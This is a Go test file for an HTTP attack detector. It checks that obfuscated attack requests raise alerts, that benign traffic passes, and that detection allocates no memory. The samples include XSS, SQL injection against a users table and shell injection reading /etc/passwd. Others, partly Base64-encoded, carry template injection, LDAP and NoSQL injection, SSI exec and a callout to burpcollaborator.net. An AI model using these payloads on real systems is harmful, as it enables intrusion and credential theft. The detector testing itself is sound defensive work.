//go:build minirehs_regions

package secvec_test

import (
	"testing"

	sv "github.com/yaklang/secvec"
)

func TestHTTPProtocolAndDeobfuscationZeroAlloc(t *testing.T) {
	d, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace
	defer w.Close()
	w.SetFramingOptions(sv.HTTPFramingOptions{WireMessage: true})

	// 1. Single-scalar nested Protobuf submessage (e.g. Chrome GetHints J\x02\x08\x06) must pass without false REVIEW.
	protoBody := "\n\x10\n\x0eliliputing.com\x10\x14\x10\x17\x18\x02\"\x18\n\x16http://liliputing.com/(\x03(\x02:\x05en-USJ\x02\x08\x06"
	protoReq := []byte("POST /v1:GetHints?key=AIzaSyTestKey12345 HTTP/1.1\r\nHost: optimizationguide-pa.googleapis.com\r\nContent-Type: application/x-protobuf\r\nContent-Length: 65\r\n\r\n" + protoBody)
	det, err := d.DetectInto(protoReq, cfg, nil, &w)
	if err != nil || det.Alert || det.Review || det.Incomplete {
		t.Fatalf("expected single-scalar nested Protobuf submessage to pass cleanly: err=%v alert=%t review=%t inc=%t", err, det.Alert, det.Review, det.Incomplete)
	}

	// 2. Chromium DomainReliability beacon with protocol="SPDY" and status="tcp.connection.closed"
	beaconBody := `{"entries":[{"failure_data":{"custom_error":"net::ERR_CONNECTION_CLOSED"},"network_changed":false,"protocol":"SPDY","request_age_ms":136,"request_elapsed_ms":24,"sample_rate":1.0,"server_ip":"127.0.0.1:8081","status":"tcp.connection.closed","url":"https://beacons.gcp.gvt2.com/","was_proxied":true}],"reporter":"chrome"}`
	beaconReq := []byte("POST /domainreliability/upload HTTP/1.1\r\nHost: beacons.gcp.gvt2.com\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: 320\r\n\r\n" + beaconBody)
	det, err = d.DetectInto(beaconReq, cfg, nil, &w)
	if err != nil || det.Alert || det.Review || det.Resolution != sv.HTTPResolvedProxy {
		t.Fatalf("expected SPDY DomainReliability beacon to resolve via HTTPResolvedProxy: err=%v alert=%t review=%t res=%#x", err, det.Alert, det.Review, det.Resolution)
	}

	// 3. Multi-label public FQDN starting with "localhost." (not RFC 6761 .localhost TLD) must not trigger AtkAuthTamper
	qqReq := []byte("GET /pc_querystatus?appid=1001&r=0.19 HTTP/1.1\r\nHost: localhost.ptlogin2.qq.com:4301\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
	det, err = d.DetectInto(qqReq, cfg, nil, &w)
	if err != nil || det.Alert || det.Review {
		t.Fatalf("expected public FQDN localhost.ptlogin2.qq.com to pass cleanly: err=%v alert=%t review=%t", err, det.Alert, det.Review)
	}
	// RFC 6761 .localhost spoof in X-Forwarded-Host must still alert
	spoofReq := []byte("GET /admin HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-Host: admin.localhost\r\n\r\n")
	det, err = d.DetectInto(spoofReq, cfg, nil, &w)
	if err != nil || !det.Alert {
		t.Fatalf("expected X-Forwarded-Host: admin.localhost to alert: err=%v alert=%t", err, det.Alert)
	}

	// 4. Search-engine Referer with CJK natural-language SQL discussion and natural English prose collisions
	benignCases := []string{
		"POST /fd/ls/lsp.aspx HTTP/1.1\r\nHost: cn.bing.com\r\nReferer: https://cn.bing.com/search?q=site:segmentfault.com%20union%20select%20%E5%85%B3%E9%94%AE%E5%AD%97%E6%80%8E%E4%B9%88%E7%94%A8\r\nContent-Type: text/plain\r\nContent-Length: 2\r\n\r\nok",
		"GET /collect?msg=The%20union%20leaders%20select%20their%20representatives%20from%20among%20the%20members. HTTP/1.1\r\nHost: analytics.example.com\r\n\r\n",
		"GET /fd/ls/l?IG=The%20doctor%20advised:%20in%20the%20case%20when%20you%20feel%20chest%20pain,%20seek%20medical%20help%20immediately.%20then,%20we%20can%20address%20the%20issue%20promptly%20and%20effectively. HTTP/1.1\r\nHost: cn.bing.com\r\n\r\n",
	}
	for i, tc := range benignCases {
		det, err = d.DetectInto([]byte(tc), cfg, nil, &w)
		if err != nil || det.Alert || det.Review {
			t.Fatalf("benign prose/search case %d failed: err=%v alert=%t review=%t attr=%+v evid=%+v res=%#x", i, err, det.Alert, det.Review, det.Attribution, det.Evidence, det.Resolution)
		}
	}
	// Real Referer SQLi must still alert
	realRefSQLi := []byte("GET / HTTP/1.1\r\nHost: shop.example.com\r\nReferer: https://shop.example.com/item?id=1'%20UNION%20SELECT%201,username,password%20FROM%20users--\r\n\r\n")
	det, err = d.DetectInto(realRefSQLi, cfg, nil, &w)
	if err != nil || !det.Alert {
		t.Fatalf("expected real Referer SQLi to alert: err=%v alert=%t", err, det.Alert)
	}

	// 5. Obfuscated JS bracket/escape/concat/JSFuck and Base64-peeled attacks must alert with 0 heap allocations
	attackCases := [][]byte{
		[]byte("GET /xss?name=parent%5B%27%5Cx65%5Cx76%5Cx61%5Cx6c%27%5D%28%27alert(1)%27%29 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
		[]byte("GET /xss?name=top%5B%27%5Cu%7B0061%7D%5Cu%7B006c%7D%5Cu%7B0065%7D%5Cu%7B0072%7D%5Cu%7B0074%7D%27%5D%281%29 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
		[]byte("GET /xss?name=window%5B%27ale%27%2B%27rt%27%5D%28window%5B%27doc%27%2B%27ument%27%5D%5B%27domain%27%5D%29 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
		[]byte("GET /xss?name=self%5B%2F*foo*%2F%27alert%27%2F*bar*%2F%5D%281%29 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
		[]byte("GET /xss?name=globalThis%5B%2Fal%2F.source%2B%2Fert%2F.source%5D%28%2FXSS%2F.source%29 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
		[]byte("GET /xss?name=this%5B%28%2B%7B%7D%2B%5B%5D%29%5B%2B%21%21%5B%5D%5D%2B%28%21%5B%5D%2B%5B%5D%29%5B%2B%21%21%5B%5D%5D%5D%281%29 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
		[]byte("PUT /?retain=e3sgMzMzMSozMzMwIH19 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
		[]byte("GET /sqli?id=%7B%22id%22%3A%22MSB8fCB3aG9hbWkgfHwg%22%7D HTTP/1.1\r\nHost: app.invalid\r\n\r\n"),
	}
	for i, req := range attackCases {
		det, err = d.DetectInto(req, cfg, nil, &w)
		if err != nil || !det.Alert {
			t.Fatalf("expected obfuscated attack case %d to alert: err=%v alert=%t review=%t", i, err, det.Alert, det.Review)
		}
	}

	allocs := testing.AllocsPerRun(200, func() {
		for _, req := range attackCases {
			_, _ = d.DetectInto(req, cfg, nil, &w)
		}
	})
	if allocs != 0 {
		t.Fatalf("expected 0 heap allocations on DetectInto hot path, got %.2f allocs/op", allocs)
	}
}

func TestHTTPDeobfCoverageAndZeroAlloc(t *testing.T) {
	d, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace
	defer w.Close()
	w.SetFramingOptions(sv.HTTPFramingOptions{WireMessage: true})

	// Multi-layer Base64 in URLPath (pure alphanumeric segment, no symbols), Base64 NoSQL/LDAP/Mail/SSTI/SSI/Shell/SQLi,
	// JSON \u00HH -> %XX -> Base64, HTML entity / NUL obfuscated XSS, quote-split shell, Homoglyph curl, scanner UA.
	attacks := []struct {
		name string
		raw  string
	}{
		{"b64_urlpath_xss", "GET /Ij48c3ZnIG9ubG9hZD1hbGVydCgxKT4= HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_urlpath_ssti", "GET /e3sxMzM3KjEzMzh9fQ== HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_urlpath_ssi", "GET /PCEtLSNlY2hvIC0tPg== HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_mail_quit", "GET /?q=DQpRVUlUDQo= HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_mail_rcpt", "GET /?q=ClJDUFQgVE86IHRlc3RAZXZpbC5jb20K HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_nosql_where", "GET /?q=dHJ1ZSwgJHdoZXJlOiAnOTkgPT0gODgn HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_nosql_db", "GET /?q=ZGIuaW5qZWN0aW9uLmluc2VydCh7c3VjY2VzczoxfSk7 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_ldap_filter", "GET /?q=KCYodWlkPWFkbWluKSghKCYoMT0wKSh1c2VyUGFzc3dvcmQ9cSkpKSk= HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_ldap_oid", "GET /?q=dXNlclBhc3N3b3JkOjIuNS4xMy4xODo9MTIz HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_ssti_freemarker", "GET /?q=PCNhc3NpZ24gZXggPSAiZnJlZW1hcmtlci50ZW1wbGF0ZS51dGlsaXR5LkV4ZWN1dGUiP25ldygpPiR7IGV4KCJpZCIpfQ== HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_shell_ifs", "GET /?q=O2dldGVudCRJRlMkOWhvc3RzJElGUyQ5c29tZWhvc3QuYnVycGNvbGxhYm9yYXRvci5uZXQ7ZWNobyRJRlMkOSQoKDM0ODIqNzMwMSkpOw== HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_unc_share", "GET /?q=XFw6OjFcYyRcdXNlcnNcZGVmYXVsdFxudHVzZXIuZGF0 HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"b64_sqli_json_extract", "GET /?q=MTIzKSBBTkQgMTI9MTIgIEFORCBKU09OX0RFUFRIKCd7fScpICE9IDI1MjE= HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"xss_nul_script", "GET /?q=%3C%3Cscr%00ipt/src=http://xss.com/xss.js%3E%3C/script HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"xss_hex_ent_js", "GET /?q=%3CIMG%20SRC=j%26%23X41vascript:alert(%27test%27)%3E HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"rce_quote_split", "POST / HTTP/1.1\r\nHost: app.invalid\r\nContent-Type: application/json\r\nContent-Length: 35\r\n\r\n{\"a\": \"; cat /et'c/pa'ss'wd\"}"},
		{"rce_backtick_id", "POST / HTTP/1.1\r\nHost: app.invalid\r\nContent-Type: application/json\r\nContent-Length: 37\r\n\r\n{\"a\": \"ax--exec=`id`--remote=origin\"}"},
		{"rce_homoglyph_curl", "POST / HTTP/1.1\r\nHost: app.invalid\r\nContent-Type: application/json\r\nContent-Length: 49\r\n\r\n{\"a\": \"`curl -L http://\u24bc\u24c4\u24c4\u24bc\u24c1\u24ba.\u24b8\u24c4\u24c2`\"}"},
		{"ua_openvas", "GET / HTTP/1.1\r\nHost: app.invalid\r\nUser-Agent: Mozilla/5.0 [en] (X11, U; OpenVAS-VT 22.4.1)\r\n\r\n"},
		{"ua_ffuf", "GET / HTTP/1.1\r\nHost: app.invalid\r\nUser-Agent: Fuzz Faster U Fool v2.0.0\r\n\r\n"},
		{"ua_nuclei", "GET / HTTP/1.1\r\nHost: app.invalid\r\nUser-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)\r\n\r\n"},
		{"ua_nasl", "GET / HTTP/1.1\r\nHost: app.invalid\r\nUser-Agent: mercuryboard_user_agent_sql_injection.nasl'\r\n\r\n"},
	}

	// Skip the intentional non-SSI echo case above: replace with actual <!--#exec cmd="ls" -->
	attacks[2] = struct{ name, raw string }{"b64_urlpath_ssi", "GET /PCEtLSNleGVjIGNtZD0ibHMiIC0tPg== HTTP/1.1\r\nHost: app.invalid\r\n\r\n"}

	for _, tc := range attacks {
		det, err := d.DetectInto([]byte(tc.raw), cfg, nil, &w)
		if err != nil || !det.Alert {
			t.Errorf("attack %s failed to alert: err=%v alert=%t review=%t inc=%t attr=%+v evid=%+v",
				tc.name, err, det.Alert, det.Review, det.Incomplete, det.Attribution, det.Evidence)
		}
	}

	// Benign controls must not alert or review.
	benigns := []struct {
		name string
		raw  string
	}{
		{"prose_semicolon", "GET /?q=The%20Senora%20found%20herself%20a%20heroine%3B%20more%20than%20that%2C%20she%20became%20aware HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"js_title", "GET /?q=JavaScript%3A%20Basics%20of%20JavaScript%20Language HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"benign_b64_path", "GET /SGVsbG8gV29ybGQsIHRoaXMgaXMgYSBwbGFpbiBtZXNzYWdl HTTP/1.1\r\nHost: app.invalid\r\n\r\n"},
		{"benign_chrome_ua", "GET / HTTP/1.1\r\nHost: app.invalid\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36\r\n\r\n"},
	}
	for _, tc := range benigns {
		det, err := d.DetectInto([]byte(tc.raw), cfg, nil, &w)
		if err != nil || det.Alert || det.Review {
			t.Errorf("benign %s falsely triggered: err=%v alert=%t review=%t attr=%+v evid=%+v",
				tc.name, err, det.Alert, det.Review, det.Attribution, det.Evidence)
		}
	}

	// Verify 0 allocations per op on representative new paths.
	allocSamples := [][]byte{
		[]byte(attacks[0].raw),
		[]byte(attacks[4].raw),
		[]byte(attacks[14].raw),
		[]byte(attacks[18].raw),
		[]byte(benigns[0].raw),
	}
	allocs := testing.AllocsPerRun(200, func() {
		for _, req := range allocSamples {
			_, _ = d.DetectInto(req, cfg, nil, &w)
		}
	})
	if allocs != 0 {
		t.Fatalf("expected 0 heap allocations on new deobf paths, got %.2f allocs/op", allocs)
	}
}
